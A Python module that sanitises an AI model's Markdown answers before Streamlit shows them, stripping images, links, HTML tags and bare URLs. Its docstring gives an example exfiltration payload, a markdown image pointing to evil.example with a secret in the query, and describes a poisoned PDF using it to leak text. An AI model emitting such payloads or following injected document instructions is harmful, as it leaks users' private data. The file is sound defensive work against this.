"""Makes AI output safe to show on screen.

Why: Streamlit renders the answer as Markdown. A markdown image such as
![x](https://evil.example/?q=secret) makes the browser fetch that address
by itself. A poisoned PDF could use this to leak text. We remove images,
HTML tags and clickable links before the answer reaches the screen.
"""
import re

IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
LINK = re.compile(r"\[([^\]]+)\]\((?:https?|ftp|javascript|data):[^)]*\)", re.IGNORECASE)
HTML_TAG = re.compile(r"</?(?:img|script|iframe|object|embed|a|style|link|form|input)\b[^>]*>", re.IGNORECASE)
BARE_URL = re.compile(r"https?://[^\s)>\]]+", re.IGNORECASE)


def clean_output(text: str) -> str:
    text = IMAGE.sub(lambda m: f"[image removed: {m.group(1)}]" if m.group(1) else "[image removed]", text)
    text = LINK.sub(lambda m: m.group(1), text)          # keep link text, drop the address
    text = HTML_TAG.sub("", text)
    text = BARE_URL.sub("[link removed]", text)
    return text